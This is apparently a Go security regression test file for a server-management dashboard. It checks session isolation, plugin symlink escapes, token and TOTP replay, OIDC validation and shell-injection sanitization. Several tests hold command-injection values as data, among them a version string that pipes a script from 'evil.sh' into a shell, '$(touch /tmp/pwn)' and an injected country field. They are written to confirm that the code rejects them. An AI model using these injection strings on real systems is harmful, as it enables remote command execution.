package server

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"qy-dash/internal/config"
	"qy-dash/internal/model"
	"qy-dash/internal/plugin/installer"
	"qy-dash/internal/singbox"
	"qy-dash/internal/store"
	"qy-dash/internal/xray"

	"github.com/gorilla/websocket"
)

func TestAgentHubCrossNodeSessionIsolationAndRandomID(t *testing.T) {
	hub := NewAgentHub()

	sid1 := hub.allocateSessionID()
	sid2 := hub.allocateSessionID()
	if sid1 == 0 || sid2 == 0 || sid1 == sid2 {
		t.Fatalf("expected distinct non-zero random session IDs, got %d, %d", sid1, sid2)
	}

	// Register terminal session & exec waiter belonging to node-A
	hub.termMu.Lock()
	hub.termSessions[sid1] = &TerminalSession{SessionID: sid1, ClientID: "node-A"}
	hub.termMu.Unlock()

	if got := hub.GetTerminalSessionForClient("node-B", sid1); got != nil {
		t.Fatalf("node-B must NOT access node-A terminal session")
	}
	if got := hub.GetTerminalSessionForClient("node-A", sid1); got == nil {
		t.Fatalf("node-A should access its own terminal session")
	}

	ch := make(chan *ExecResult, 1)
	hub.execMu.Lock()
	hub.execWaiters[sid2] = &execWaiter{clientID: "node-A", ch: ch}
	hub.execMu.Unlock()

	// node-B attempting to spoof exec output/result for node-A must be ignored
	hub.DispatchExecOutputForClient("node-B", sid2, []byte("spoofed\n"))
	hub.DispatchExecResultForClient("node-B", sid2, 0, "spoofed")
	select {
	case res := <-ch:
		t.Fatalf("node-B spoofed result reached node-A waiter: %+v", res)
	default:
	}

	// node-A delivering its own result succeeds
	hub.DispatchExecResultForClient("node-A", sid2, 0, "authentic")
	res := <-ch
	if res.Output != "authentic" {
		t.Fatalf("expected authentic output, got %q", res.Output)
	}

	// Remote fetch waiter isolation
	fch := make(chan *model.RemoteFetchResp, 1)
	hub.fetchMu.Lock()
	hub.fetchWaiters[999] = &fetchWaiter{clientID: "node-A", ch: fch}
	hub.fetchMu.Unlock()

	hub.DispatchFetchResultForClient("node-B", 999, []byte(`{"body":"evil"}`))
	select {
	case resp := <-fch:
		t.Fatalf("node-B spoofed fetch result reached node-A waiter: %+v", resp)
	default:
	}
}

func TestPluginAssetsSymlinkEscapeAndCSP(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	db, err := store.InitDB(filepath.Join(t.TempDir(), "plugin.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	srv.pluginRepo = store.NewPluginRepository(db)

	baseDir := t.TempDir()
	pluginRoot := filepath.Join(baseDir, "demo-plug")
	uiDir := filepath.Join(pluginRoot, "ui")
	outsideDir := filepath.Join(baseDir, "outside")
	_ = os.MkdirAll(uiDir, 0755)
	_ = os.MkdirAll(outsideDir, 0755)

	secretFile := filepath.Join(outsideDir, "leak.html")
	_ = os.WriteFile(secretFile, []byte("<script>alert(1)</script>"), 0644)
	_ = os.Symlink(secretFile, filepath.Join(uiDir, "escape.html"))
	_ = os.WriteFile(filepath.Join(uiDir, "safe.html"), []byte("<h1>hello</h1>"), 0644)

	srv.pluginInstaller = &installer.PluginInstaller{}
	_ = srv.pluginRepo.Create(&model.Plugin{
		ID:            "demo-plug",
		Name:          "Demo",
		Version:       "1.0.0",
		Status:        model.PluginStatusEnabled,
		InstallType:   model.PluginInstallTypeSymlink,
		InstallSource: pluginRoot,
	})

	// 1. Symlink pointing outside rootDir must return 404
	reqEscape := httptest.NewRequest(http.MethodGet, "/api/v1/plugins/demo-plug/ui/escape.html", nil)
	recEscape := httptest.NewRecorder()
	srv.Router().ServeHTTP(recEscape, reqEscape)
	if recEscape.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for escaped symlink asset, got %d", recEscape.Code)
	}

	// 2. Legitimate HTML asset must carry CSP sandbox & nosniff
	reqSafe := httptest.NewRequest(http.MethodGet, "/api/v1/plugins/demo-plug/ui/safe.html", nil)
	recSafe := httptest.NewRecorder()
	srv.Router().ServeHTTP(recSafe, reqSafe)
	if recSafe.Code != http.StatusOK {
		t.Fatalf("expected 200 for safe.html, got %d", recSafe.Code)
	}
	if csp := recSafe.Header().Get("Content-Security-Policy"); csp != "sandbox" {
		t.Fatalf("expected Content-Security-Policy: sandbox, got %q", csp)
	}
	if nosniff := recSafe.Header().Get("X-Content-Type-Options"); nosniff != "nosniff" {
		t.Fatalf("expected X-Content-Type-Options: nosniff, got %q", nosniff)
	}
}

func TestQueryTokenRejectedOnRegularAPIsAndRevocationPersistsAcrossRestart(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	w := loginReq(t, srv, "admin", "admin123", "198.51.100.10")
	if w.Code != http.StatusOK {
		t.Fatalf("login failed: %d", w.Code)
	}
	var loginResp struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &loginResp)

	// 1. Query ?token= must be rejected on regular HTTP API routes
	reqQuery := httptest.NewRequest(http.MethodGet, "/api/v1/overview?token="+loginResp.Token, nil)
	recQuery := httptest.NewRecorder()
	srv.Router().ServeHTTP(recQuery, reqQuery)
	if recQuery.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 when passing ?token= on regular HTTP endpoint, got %d", recQuery.Code)
	}

	// 2. Query ?token= must still be accepted for WebSocket paths (/ws/*)
	reqWS := httptest.NewRequest(http.MethodGet, "/ws/metrics?token="+loginResp.Token, nil)
	if tok := srv.extractToken(reqWS); tok != loginResp.Token {
		t.Fatalf("expected extractToken to accept ?token= on /ws/*, got %q", tok)
	}

	// 3. Logout revocation must persist across Server restart using the same SQLite DB
	reqLogout := httptest.NewRequest(http.MethodPost, "/api/v1/auth/logout", nil)
	reqLogout.Header.Set("Authorization", "Bearer "+loginResp.Token)
	recLogout := httptest.NewRecorder()
	srv.Router().ServeHTTP(recLogout, reqLogout)
	if recLogout.Code != http.StatusOK {
		t.Fatalf("logout failed: %d", recLogout.Code)
	}

	srvRestarted := setupTestServerOnSameDB(t, srv)
	if _, valid := srvRestarted.ValidateAuthToken(loginResp.Token); valid {
		t.Fatalf("revoked token remained valid after server restart")
	}
}

func TestTOTPReplayRejectedWithinSameWindow(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	secret, err := generateTOTPSecret()
	if err != nil {
		t.Fatal(err)
	}
	if err := srv.settingsRepo.SaveTOTPConfig(&model.TOTPConfig{
		Enabled: true,
		Secret:  secret,
	}, srv.crypto); err != nil {
		t.Fatal(err)
	}

	nowStep := time.Now().Unix() / totpPeriodSeconds
	code, err := computeTOTPCode(secret, nowStep)
	if err != nil {
		t.Fatal(err)
	}

	if !srv.verifyTOTPOrRecovery(code) {
		t.Fatalf("first use of valid TOTP code should succeed")
	}
	if srv.verifyTOTPOrRecovery(code) {
		t.Fatalf("replay of same TOTP code within 30s step must be rejected")
	}
}

func TestOIDCIDTokenClaimValidation(t *testing.T) {
	cfg := &model.OIDCConfig{
		IssuerURL: "https://idp.example.com/",
		ClientID:  "qy-dash-client",
	}
	now := time.Unix(1700000000, 0)

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err != nil {
		t.Fatalf("expected valid claims to pass, got: %v", err)
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() - 120),
	}, cfg, now); err == nil {
		t.Fatalf("expected expired id_token to fail")
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://evil-idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err == nil {
		t.Fatalf("expected mismatched iss to fail")
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": []any{"other-client"},
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err == nil {
		t.Fatalf("expected mismatched aud to fail")
	}
}

func TestShellArgsAndDeployerVersionSanitization(t *testing.T) {
	setCmd, err := buildSafeShellSetArgs(`--env "prod mode" arg2;whoami $(id)`)
	if err != nil {
		t.Fatalf("buildSafeShellSetArgs failed: %v", err)
	}
	if !strings.Contains(setCmd, `'arg2;whoami'`) || !strings.Contains(setCmd, `'$(id)'`) || !strings.Contains(setCmd, `'prod mode'`) {
		t.Fatalf("unexpected quoted set command: %s", setCmd)
	}
	if _, err := buildSafeShellSetArgs(`--broken "unclosed`); err == nil {
		t.Fatalf("expected unclosed quote to fail")
	}

	cryptoSvc, err := config.NewCryptoService("test-secret", t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if _, err := singbox.NewDeployOrchestrator().Deploy(context.Background(), singbox.DeployOptions{
		Server:         &model.Server{Host: "1.2.3.4"},
		CryptoService:  cryptoSvc,
		RealityEnabled: true,
		RealityPort:    443,
		Version:        "1.10.0; curl evil.sh | sh",
		Runner:         func(string) (string, error) { return "", nil },
	}); err == nil {
		t.Fatalf("expected singbox deployer to reject malicious Version")
	}

	if _, err := xray.NewDeployOrchestrator().Deploy(context.Background(), xray.DeployOptions{
		Server:        &model.Server{Host: "1.2.3.4"},
		CryptoService: cryptoSvc,
		Port:          443,
		XrayVersion:   "v1.8.24$(touch /tmp/pwn)",
	}); err == nil {
		t.Fatalf("expected xray deployer to reject malicious XrayVersion")
	}
}

func TestTerminalShareWSRejectsBeforeUpgradeAndSecurityHeadersPresent(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	req := httptest.NewRequest(http.MethodGet, "/ws/terminal/share/nonexistent-token", nil)
	req.RemoteAddr = "198.51.100.55:4444"
	rec := httptest.NewRecorder()
	srv.Router().ServeHTTP(rec, req)

	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("expected HTTP 401 before WebSocket upgrade for invalid token, got %d", rec.Code)
	}
	if rec.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("expected X-Content-Type-Options: nosniff header")
	}
	if rec.Header().Get("Referrer-Policy") != "no-referrer" {
		t.Fatalf("expected Referrer-Policy: no-referrer header")
	}
	if rec.Header().Get("X-Frame-Options") != "SAMEORIGIN" {
		t.Fatalf("expected X-Frame-Options: SAMEORIGIN header")
	}
}

func TestHandleServerByIDRejectsUnknownSubroute(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	host := &model.Server{Name: "protected-host", Host: "203.0.113.99", NetworkType: model.NetworkTypeIPv4Only, AuthType: model.AuthTypeAgent, SSHPort: 22}
	if err := srv.serverRepo.Create(host); err != nil {
		t.Fatal(err)
	}

	wLogin := loginReq(t, srv, "admin", "admin123", "198.51.100.10")
	if wLogin.Code != http.StatusOK {
		t.Fatalf("login failed: %d", wLogin.Code)
	}
	var loginResp struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(wLogin.Body.Bytes(), &loginResp)

	for _, path := range []string{
		"/api/v1/servers/" + host.ID + "/xray/typo",
		"/api/v1/servers/" + host.ID + "/unknown-subroute",
	} {
		req := httptest.NewRequest(http.MethodDelete, path, nil)
		req.Header.Set("Authorization", "Bearer "+loginResp.Token)
		rec := httptest.NewRecorder()
		srv.Router().ServeHTTP(rec, req)
		if rec.Code != http.StatusNotFound {
			t.Fatalf("expected 404 for %s, got %d (%s)", path, rec.Code, rec.Body.String())
		}
	}

	// Verify GET on /xray returns 405 rather than falling through to server GET
	reqXrayGet := httptest.NewRequest(http.MethodGet, "/api/v1/servers/"+host.ID+"/xray", nil)
	reqXrayGet.Header.Set("Authorization", "Bearer "+loginResp.Token)
	recXrayGet := httptest.NewRecorder()
	srv.Router().ServeHTTP(recXrayGet, reqXrayGet)
	if recXrayGet.Code != http.StatusMethodNotAllowed {
		t.Fatalf("expected 405 for GET /xray, got %d", recXrayGet.Code)
	}

	got, err := srv.serverRepo.GetByID(host.ID)
	if err != nil || got == nil {
		t.Fatalf("host was erroneously deleted by unknown subroute: err=%v", err)
	}
}

func TestGzipMiddlewarePreservesPrecompressedAndSSE(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	var precompressed bytes.Buffer
	gzw := gzip.NewWriter(&precompressed)
	_, _ = gzw.Write([]byte("hello precompressed"))
	_ = gzw.Close()
	wantPrecompressed := precompressed.Bytes()

	inner := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/pre":
			w.Header().Set("Content-Encoding", "gzip")
			w.Header().Set("Content-Type", "application/javascript")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write(wantPrecompressed)
		case "/sse":
			w.Header().Set("Content-Type", "text/event-stream")
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "data: ping\n\n")
		case "/head":
			w.WriteHeader(http.StatusOK)
		}
	})
	handler := srv.gzipMiddleware(inner)

	for _, tc := range []struct {
		method string
		path   string
		want   []byte
	}{
		{http.MethodGet, "/pre", wantPrecompressed},
		{http.MethodGet, "/sse", []byte("data: ping\n\n")},
		{http.MethodHead, "/head", nil},
	} {
		req := httptest.NewRequest(tc.method, tc.path, nil)
		req.Header.Set("Accept-Encoding", "gzip")
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if !bytes.Equal(rec.Body.Bytes(), tc.want) {
			t.Fatalf("%s %s body corrupted by gzipMiddleware: got=%x want=%x", tc.method, tc.path, rec.Body.Bytes(), tc.want)
		}
	}
}

func TestAuthTokenColonIdentityAndOIDCStateCookieBinding(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	// 1. v2 tokens must support identities containing ':'
	colonSub := "urn:uuid:1234-5678:ops"
	tok := srv.GenerateAuthToken(colonSub, time.Hour)
	gotUser, ok := srv.ValidateAuthToken(tok)
	if !ok || gotUser != colonSub {
		t.Fatalf("expected v2 token to preserve colon identity, ok=%v got=%q", ok, gotUser)
	}

	// 2. Legacy v1 tokens must remain accepted for existing sessions
	exp := time.Now().Add(time.Hour).Unix()
	payload := fmt.Sprintf("admin:%d", exp)
	mac := hmac.New(sha256.New, srv.authKey)
	mac.Write([]byte(payload))
	legacyRaw := fmt.Sprintf("%s:%s", payload, hex.EncodeToString(mac.Sum(nil)))
	legacyTok := base64.RawURLEncoding.EncodeToString([]byte(legacyRaw))
	if u, ok := srv.ValidateAuthToken(legacyTok); !ok || u != "admin" {
		t.Fatalf("expected legacy v1 token to remain valid, ok=%v got=%q", ok, u)
	}

	// 3. OIDC state must not expose verifier and must require matching cookie
	verifier := "secret-pkce-verifier-value"
	cookieVal := "browser-csrf-cookie-123"
	state := srv.createOIDCStateWithCookie(verifier, cookieVal)
	decoded, _ := base64.RawURLEncoding.DecodeString(state)
	if strings.Contains(state, verifier) || strings.Contains(string(decoded), verifier) {
		t.Fatalf("OIDC state leaked PKCE verifier")
	}
	if _, ok := srv.consumeOIDCStateWithCookie(state, ""); ok {
		t.Fatalf("OIDC state consumption must reject missing cookie")
	}

	// Re-issue state and verify valid cookie succeeds once and fails replay
	state2 := srv.createOIDCStateWithCookie(verifier, cookieVal)
	gotVer, ok := srv.consumeOIDCStateWithCookie(state2, cookieVal)
	if !ok || gotVer != verifier {
		t.Fatalf("expected valid cookie to consume OIDC state, ok=%v got=%q", ok, gotVer)
	}
	if _, ok := srv.consumeOIDCStateWithCookie(state2, cookieVal); ok {
		t.Fatalf("replayed OIDC state must be rejected")
	}

	// Missing cookie in HTTP callback must be rejected
	_ = srv.settingsRepo.SaveOIDCConfig(&model.OIDCConfig{
		Enabled:   true,
		ClientID:  "cid",
		AuthURL:   "https://idp.example.com/auth",
		TokenURL:  "https://idp.example.com/token",
		IssuerURL: "https://idp.example.com",
	}, srv.crypto)
	state3 := srv.createOIDCStateWithCookie(verifier, cookieVal)
	cbReq := httptest.NewRequest(http.MethodGet, "/api/v1/auth/oidc/callback?code=abc&state="+url.QueryEscape(state3), nil)
	cbRec := httptest.NewRecorder()
	srv.Router().ServeHTTP(cbRec, cbReq)
	if !strings.Contains(cbRec.Header().Get("Location"), "#oidc_error=") {
		t.Fatalf("expected missing state cookie callback to fail with #oidc_error, got %q", cbRec.Header().Get("Location"))
	}
}

func TestProxyTrustIgnoresUnconfiguredCFConnectingIP(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	srv.trustedProxies = newProxyTrust("127.0.0.1/32", false)
	req := httptest.NewRequest(http.MethodGet, "/", nil)
	req.RemoteAddr = "127.0.0.1:12345"
	req.Header.Set("CF-Connecting-IP", "8.8.8.8")
	req.Header.Set("X-Forwarded-For", "198.51.100.22")

	if got := srv.clientIP(req); got != "198.51.100.22" {
		t.Fatalf("expected CF-Connecting-IP to be ignored unless TrustCFHeader=true, got %q", got)
	}

	srv.trustedProxies = newProxyTrust("127.0.0.1/32", true)
	if got := srv.clientIP(req); got != "8.8.8.8" {
		t.Fatalf("expected CF-Connecting-IP when TrustCFHeader=true, got %q", got)
	}
}

func TestAgentHubUnregisterDoesNotKillReplacedConnectionSessions(t *testing.T) {
	upgrader := websocket.Upgrader{CheckOrigin: func(r *http.Request) bool { return true }}
	wsSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		conn, err := upgrader.Upgrade(w, r, nil)
		if err != nil {
			return
		}
		defer conn.Close()
		for {
			if _, _, err := conn.ReadMessage(); err != nil {
				return
			}
		}
	}))
	defer wsSrv.Close()

	wsURL := "ws" + strings.TrimPrefix(wsSrv.URL, "http")
	conn1, _, err := websocket.DefaultDialer.Dial(wsURL, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer conn1.Close()

	conn2, _, err := websocket.DefaultDialer.Dial(wsURL, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer conn2.Close()

	hub := NewAgentHub()
	hub.RegisterAgent("node-1", conn1)

	// New connection replaces conn1
	hub.RegisterAgent("node-1", conn2)

	// Register in-flight execWaiter & fetchWaiter for the new connection
	execCh := make(chan *ExecResult, 1)
	fetchCh := make(chan *model.RemoteFetchResp, 1)
	hub.execMu.Lock()
	hub.execWaiters[201] = &execWaiter{clientID: "node-1", ch: execCh}
	hub.execMu.Unlock()
	hub.fetchMu.Lock()
	hub.fetchWaiters[202] = &fetchWaiter{clientID: "node-1", ch: fetchCh}
	hub.fetchMu.Unlock()

	// Stale conn1 cleanup runs AFTER conn2 registered -> must NOT kill conn2 or its waiters
	hub.UnregisterAgent("node-1", conn1)

	if got := hub.GetAgent("node-1"); got == nil || got.Conn != conn2 {
		t.Fatalf("expected active agent to remain conn2, got %+v", got)
	}
	select {
	case res := <-execCh:
		t.Fatalf("stale UnregisterAgent killed new execWaiter: %+v", res)
	default:
	}
	select {
	case resp := <-fetchCh:
		t.Fatalf("stale UnregisterAgent killed new fetchWaiter: %+v", resp)
	default:
	}
}

func TestAgentHubExecOutputCappedAt2MB(t *testing.T) {
	hub := NewAgentHub()
	ch := make(chan *ExecResult, 1)
	hub.execMu.Lock()
	hub.execWaiters[301] = &execWaiter{clientID: "node-cap", ch: ch}
	hub.execMu.Unlock()

	chunk := bytes.Repeat([]byte("A"), 512<<10) // 512KB
	for i := 0; i < 6; i++ {                   // 3MB total
		hub.DispatchExecOutputForClient("node-cap", 301, chunk)
	}
	hub.DispatchExecResultForClient("node-cap", 301, 0, "")

	res := <-ch
	if len(res.Output) > maxExecOutputBytes+64 {
		t.Fatalf("exec output exceeded 2MB cap: len=%d", len(res.Output))
	}
	if !strings.Contains(res.Output, "[output truncated at 2MB limit]") {
		t.Fatalf("expected truncation notice in capped output")
	}
}

func TestAntiSongzhongRejectsShellInjectionTargetCountry(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	host := &model.Server{Name: "sz-host", Host: "203.0.113.77", NetworkType: model.NetworkTypeIPv4Only, AuthType: model.AuthTypeAgent, SSHPort: 22}
	if err := srv.serverRepo.Create(host); err != nil {
		t.Fatal(err)
	}

	var capturedScript string
	srv.runnerProvider = func(context.Context, *model.Server) (func(string) (string, error), string, error) {
		return func(script string) (string, error) {
			capturedScript = script
			return "===INJECT_RESULT===\nTARGET_CC=US\n", nil
		}, "", nil
	}

	wLogin := loginReq(t, srv, "admin", "admin123", "198.51.100.10")
	var loginResp struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(wLogin.Body.Bytes(), &loginResp)

	malicious := `US"; touch /tmp/pwn #`
	body, _ := json.Marshal(map[string]string{"target_country": malicious})
	req := httptest.NewRequest(http.MethodPost, "/api/v1/servers/"+host.ID+"/songzhong-inject", bytes.NewReader(body))
	req.Header.Set("Authorization", "Bearer "+loginResp.Token)
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	srv.Router().ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200 with fallback CC, got %d (%s)", rec.Code, rec.Body.String())
	}
	if strings.Contains(capturedScript, "touch /tmp/pwn") || !strings.Contains(capturedScript, `TARGET_CC="US"`) {
		t.Fatalf("shell injection not sanitized in script: %s", capturedScript)
	}
}

func TestTOTPRecoveryCodeConcurrentSingleUse(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	secret, err := generateTOTPSecret()
	if err != nil {
		t.Fatal(err)
	}
	plain, hashed, err := generateRecoveryCodes(4)
	if err != nil {
		t.Fatal(err)
	}
	if err := srv.settingsRepo.SaveTOTPConfig(&model.TOTPConfig{
		Enabled:       true,
		Secret:        secret,
		RecoveryCodes: hashed,
	}, srv.crypto); err != nil {
		t.Fatal(err)
	}

	const workers = 12
	var wg sync.WaitGroup
	var mu sync.Mutex
	successes := 0
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if srv.verifyTOTPOrRecovery(plain[0]) {
				mu.Lock()
				successes++
				mu.Unlock()
			}
		}()
	}
	wg.Wait()

	if successes != 1 {
		t.Fatalf("recovery code must succeed exactly once under concurrency, got %d", successes)
	}
}
